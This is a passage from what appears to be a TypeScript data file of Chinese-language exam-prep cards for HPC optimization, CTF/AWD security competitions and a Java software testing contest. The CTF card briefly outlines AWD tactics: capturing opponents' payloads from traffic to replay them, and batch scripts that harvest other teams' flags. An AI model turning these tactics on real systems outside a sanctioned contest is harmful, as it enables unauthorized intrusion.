    "coreAnswer": "1. 写自动化精度校验脚本（对比相对误差与最大绝对误差），并用 `perf` / VTune 找出占比 >80% 的核心热点函数。\n2. **算法层**：删冗余算术、循环不变量外提、查表替代昂贵初等函数。\n3. **访存层**：AoS 转 SoA、三维/二维 Cache Tiling 分块、消除伪共享。\n4. **向量层**：加 `__restrict__` 与 `#pragma omp simd` / AVX 内联函数，核对编译器向量化报告。\n5. **并行层**：OpenMP 绑核 + NUMA 首次接触初始化 + MPI 非阻塞通信计算重叠。",
    "mnemonic": "先锁精度找热点，算访向核机五层逐级压榨。",
    "pitfall": "跳过精度校验直接跑飞，答辩现场复现报错或误差超标直接零分。",
    "corpusId": "corpus-0095",
    "topicId": "topic-pac-hpc",
    "tags": [
      "PAC",
      "五层优化"
    ]
  },
  {
    "id": "cram-play-7",
    "category": "playbooks",
    "roi": "A",
    "chapterId": "ch8",
    "chapterLabel": "CISCN / 强网杯",
    "title": "CTF 线上解题赛与决赛 AWD 攻防标准作业套路",
    "recallPrompt": "CTF 初赛团队如何快速分工拿分？决赛 AWD 开场前 30 分钟必做哪三件事？",
    "coreAnswer": "- **线上初赛**：按 Pwn / Reverse / Crypto / Web 四角分工，第一时间抢各方向签到题防掉队；卡题 45 分钟换队友交叉看思路；写脚本自动化解交互题。\n- **决赛 AWD 前 30 分钟**：① 立刻全量备份 Web 源码与二进制文件并改默认口令；② 挂流量日志脚本捕获对手打来的 payload 实现反向复用；③ 优先修补高危漏洞保服务存活 Check 不扣分，再跑批量脚本收割全场弱队 Flag。",
    "mnemonic": "初赛抢签交叉看，AWD 先备份挂流量再补洞反打。",
    "pitfall": "AWD 乱改二进制破坏服务正常功能导致每轮 Check Down 失血远大于被偷 Flag。",
    "corpusId": "corpus-0104",
    "topicId": "topic-ctf-mooctest",
    "tags": [
      "CISCN",
      "AWD",
      "CTF"
    ]
  },
  {
    "id": "cram-play-8",
    "category": "playbooks",
    "roi": "A",
    "chapterId": "ch9",
    "chapterLabel": "软件测试大赛",
    "title": "开发者测试机试 95+ 高分三轮写测套路",
    "recallPrompt": "在规定机试时长内如何把被测 Java 工程的分支覆盖率与变异杀伤率双双推到高位？",
    "coreAnswer": "1. **第一轮（搭全覆盖底盘）**：先跑通所有公开构造器与方法，覆盖正常主路径、空值 `null`、空集合与所有 `throw` 异常路径，迅速把行/分支覆盖拉上 85%。\n2. **第二轮（清零黄色部分分支）**：打开 JaCoCo 报告盯紧每个黄色菱形，拆分 `&&`/`||` 短路组合与循环 0/1/多次，把分支覆盖推向 98%+。\n3. **第三轮（专杀存活变异体）**：逐行核查关系边界（测等号点）、算术运算（换非 0/1/2 输入）与对象副作用，补齐强断言收割变异得分。",
    "mnemonic": "一轮覆主干异常，二轮清黄菱短路，三轮补等号强断言杀变异。",
    "pitfall": "切忌不看覆盖率报告凭感觉堆砌重复用例，最后 10 分钟记得验证全部测试均绿灯通过无随机失败。",
    "corpusId": "corpus-0111",
    "topicId": "topic-ctf-mooctest",
    "tags": [
      "软件测试",
      "JUnit",
      "覆盖率"
    ]
  }
];

export const ALL_CRAM_ITEMS: CramItem[] = [
  ...CURATED_CRAM_ITEMS.filter((it) => it.category === 'instructor'),
  ...FORMULA_CRAM_ITEMS,
  ...CURATED_CRAM_ITEMS.filter((it) => it.category !== 'instructor'),
];
